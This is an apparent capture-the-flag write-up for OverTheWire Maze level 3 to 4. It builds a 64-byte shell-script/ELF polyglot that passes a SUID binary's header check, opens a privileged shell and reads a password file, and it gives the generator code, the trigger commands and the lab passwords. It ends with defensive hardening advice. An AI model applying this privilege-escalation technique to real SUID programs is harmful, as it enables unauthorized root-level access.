---
title: "OverTheWire Maze — Level 3 → 4"
description: "A step by step tutorial for OverTheWire Maze Level 3 → 4."
pubDate: "2025-03-16"
slug: "overTheWire-Maze-Level-3-to-4"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 4
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "elf-internals", "ghidra", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze4.html"
comments: true
readingTime: 6
---

## Login

Use the **maze3** account from the previous level.

```bash
ssh maze3@maze.labs.overthewire.org -p <PORT>
# password: deekaihiek
```

> Binary for this challenge: `/maze/maze4`

---

## Task

Abuse `/maze/maze4`’s ELF-parsing checks to make it **exec a file of our choosing**, then read `/etc/maze_pass/maze4`.

---

## A little bit of Theory

`maze4` opens the file path you provide and **pretends** it’s an ELF executable. It reads the first 52 (`0x34`) bytes into an `Elf32_Ehdr` (ELF header) and then, trusting `ehdr.e_phoff`, seeks to that offset and reads 32 (`0x20`) bytes into an `Elf32_Phdr` (program header). Then it validates:

```c
// pseudo-code (decompiled)
read(fd, &ehdr, 52);
lseek(fd, ehdr.e_phoff, SEEK_SET);
read(fd, &phdr, 32);

if (phdr.p_paddr == ehdr.e_ident[8] * ehdr.e_ident[7]  &&  st.st_size < 120) {
    puts("valid file, executing");
    execv(argv[1], NULL);
} else {
    fwrite("file not executed\n", 1, 18, stderr);
}
```

Notes:

* `ehdr.e_ident[7]` and `[8]` are bytes 7 and 8 of the file. In a valid ELF these are `EI_OSABI` and `EI_ABIVERSION`, but `maze4` never verifies the `\x7fELF` magic bytes (`e_ident[0..3]`), `e_type`, or `e_machine`, so those fields are simply whatever raw bytes sit at offsets 7 and 8.
* `phdr.p_paddr` is a 32-bit little-endian integer located **12 bytes (`0x0c`)** into the 32-byte `Elf32_Phdr` (right after `p_type`, `p_offset`, and `p_vaddr`). Because `maze4` never checks that `e_phoff >= 52`, `Elf32_Phdr` can even **overlap** inside the 52-byte header.
* The file size from `stat()` must be **< 120 bytes** (narrowing out normal compiled binaries, which carry hundreds of bytes of headers and sections).
* If the check passes, `execv(argv[1], NULL)` invokes `sys_execve` inside the privileged `maze4` process. Inside the Linux kernel, `search_binary_handler()` inspects the file's leading magic bytes: `binfmt_elf` rejects it (`-ENOEXEC`), and `binfmt_script` takes over if the file begins with `#!`. The kernel then parses the interpreter path (`/bin/sh`) and re-dispatches `execve` with `argv = ["/bin/sh", argv[1]]`, inheriting `maze4`'s SUID effective UID.

The trick: craft a 64-byte **ELF/shell polyglot** whose overlapping byte offsets satisfy the arithmetic while remaining valid `/bin/sh` script syntax on lines 1 and 2:

```text
Offset   Size  ELF field             Polyglot content
0x00     10B   e_ident[0..9]         "#!/bin/sh\n"  -> [7]='s' (0x73), [8]='h' (0x68)
0x0A      9B   e_ident[10..15]+type  "/bin/sh\n"    -> spawns interactive shell
0x13      9B   padding               "AAAAAAAAA"    -> filler up to e_phoff
0x1C      4B   ehdr.e_phoff          0x00000020     -> overlaps phdr inside header!
0x20     12B   p_type/offset/vaddr   "BBBBBBBBBBBB" -> unchecked by maze4
0x2C      4B   phdr.p_paddr          0x00002eb8     -> 0x73 * 0x68 = 0x2eb8
0x30     16B   p_filesz..p_align     "B"*16         -> finishes 32-byte phdr
```

---

## Walkthrough

### 1) Decide the values for the check

Let’s make the first 10 bytes a shebang line:

```
0..9:  "#!/bin/sh\n"
```

Those bytes at offsets 7 and 8 are:

* offset 7 = `'s'` = `0x73`
* offset 8 = `'h'` = `0x68`

So the product is:

```
0x73 * 0x68 = 0x2eb8
```

Therefore we must set **`phdr.p_paddr = 0x00002eb8`**.

### 2) Make `ehdr.e_phoff` point where we place `phdr`

`e_phoff` sits at offset **0x1c (28)** inside the first 52 bytes. We write `0x20` there so the second `read()` starts at file offset **0x20**, overlapping the tail of `ehdr` and keeping the total file to just **64 bytes (`0x40`)**. Because `/bin/sh` reads its script line-by-line, line 1 (`#!/bin/sh`) is ignored as a comment and line 2 (`/bin/sh`) immediately spawns an interactive shell—so the interpreter never tries to parse the binary `AAAA...`/`BBBB...` padding on line 3 until you exit that shell.

### 3) Lay out the file

Plan (little-endian):

```
[ 0x00 ] "#!/bin/sh\n"           (10 bytes — gives 's' and 'h' at offsets 7 & 8)
[ 0x0A ] "/bin/sh\n"             (9 bytes — body of the script)
[ 0x13 ] "A"*??                  (pad so that offset 0x1c is next)
[ 0x1C ] e_phoff = "\x20\x00\x00\x00"  (seek to 0x20 for phdr)
[ 0x20 ] phdr (32 bytes total):
         "B"*12                  (p_type,p_offset,p_vaddr padding)
         p_paddr = "\xb8\x2e\x00\x00"  (0x2eb8 little-endian)
         "B"*16                  (rest of phdr)
```

One-liner to generate such a file:

```bash
python - <<'PY' > /tmp/hello
import sys
out  = b"#!/bin/sh\n"          # 0..9
out += b"/bin/sh\n"            # 10..18 -> simple script body
# pad up to 0x1c (28)
out += b"A" * (0x1c - len(out))
# ehdr.e_phoff = 0x20
out += b"\x20\x00\x00\x00"
# At 0x20: fake phdr (32 bytes)
out += b"B"*12                  # p_type,p_offset,p_vaddr
out += b"\xb8\x2e\x00\x00"      # p_paddr = 0x2eb8
out += b"B"*16                  # rest of the phdr
sys.stdout.buffer.write(out)
PY
chmod +x /tmp/hello
```

This file is 64 bytes—well under the 120-byte ceiling—and satisfies both `maze4`'s header arithmetic and `binfmt_script` dispatch.

### 4) Trigger `maze4` and pop a shell

```bash
/maze/maze4 /tmp/hello
# prints: valid file, executing
# …and because it's a script that runs /bin/sh, you now have a shell
```

Dump the next password:

```bash
id
cat /etc/maze_pass/maze4
```

In my run, the password was:

```
ishipaeroo
```

---

## Why this works (tl;dr)

* We **fake** an ELF header in the first 52 bytes.
* By choosing a shebang `#!/bin/sh\n`, the bytes at offsets 7 and 8 are `'s'` and `'h'`, so their product is `0x2eb8`.
* We set `ehdr.e_phoff = 0x20` and place a fake `Elf32_Phdr` there with `p_paddr = 0x2eb8`.
* File size is 64 bytes (< 120) → all checks pass → `maze4` calls `execv` on our file.
* Kernel `binfmt_script` sees `#!`, launches `/bin/sh /tmp/hello` under `maze4`'s SUID effective UID, and line 2 opens an interactive shell.

---

## Inspecting the polyglot with readelf, xxd, and ltrace

You can confirm the parser differential between `maze4` and standard Linux ELF tooling with three quick commands:

* **`xxd /tmp/hello`** (or `hexdump -C /tmp/hello`): Displays the exact 64-byte layout so you can visually verify `'s'` (`0x73`) and `'h'` (`0x68`) at offsets `0x07`–`0x08`, `0x00000020` at `0x1c`, and `0x00002eb8` at `0x2c`.
* **`readelf -h /tmp/hello`**: Immediately rejects the file as not being an ELF because the `\x7fELF` magic bytes are absent—highlighting that `maze4` trusted an unvalidated `read()` directly into `Elf32_Ehdr`.
* **`ltrace /maze/maze4 /tmp/hello`**: Lets you observe `read()`, `lseek()`, and `puts("valid file, executing")` in sequence. (As with any SUID binary, tracing under `ltrace`/`strace` strips SUID privileges, so it shows the validation path without escalating.)

---

## Troubleshooting quick tips

* If you see `file not executed`, recheck:

  * `len(file) < 120`
  * At offset 0x1c you really wrote `\x20\x00\x00\x00`
  * At offset 0x20+12 you really wrote `\xb8\x2e\x00\x00`
* Make sure the file is executable: `chmod +x /tmp/hello`.
* Remember **little-endian** when writing 32-bit integers (`0x20` → `\x20\x00\x00\x00`, `0x2eb8` → `\xb8\x2e\x00\x00`), and watch out for short reads/seeks if you test malformed files under 52 bytes.

---

## Defensive takeaway: header validation and TOCTOU

`maze4` illustrates two classic systems-programming mistakes when handling untrusted file paths inside a privileged (SUID) binary:

1. **Missing magic and bounds validation:** Populating `struct Elf32_Ehdr` via `read()` does not make a file an ELF. A safe parser checks `read()`/`lseek()` return values, verifies `e_ident[EI_MAG0..EI_MAG3] == "\x7fELF"` and `e_ident[EI_CLASS] == ELFCLASS32`, rejects overlapping headers (`e_phoff >= sizeof(Elf32_Ehdr)`), and validates `e_phoff + sizeof(Elf32_Phdr) <= st.st_size` with overflow-safe arithmetic.
2. **SUID `execv()` and TOCTOU race conditions:** Calling `stat()`/`open()`/`read()` on `argv[1]` and then `execv(argv[1], NULL)` by pathname creates a classic **Time-of-Check to Time-of-Use (TOCTOU)** race: an attacker could swap `/tmp/hello` via symlink or `rename()` between validation and `execv()`. Even without a race, an SUID binary should never `execv()` an arbitrary user-writable file. Modern Linux deployments combine **`nosuid` mounts** on `/tmp`, **`fs.protected_symlinks`**, **`fstat(fd)` + `fexecve(fd, ...)`** on trusted root-owned paths, and kernel hardening that rejects `execve` calls with `argv == NULL` / `argc == 0` alongside standard compiler protections (NX, PIE/ASLR, stack canaries, Full RELRO).

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

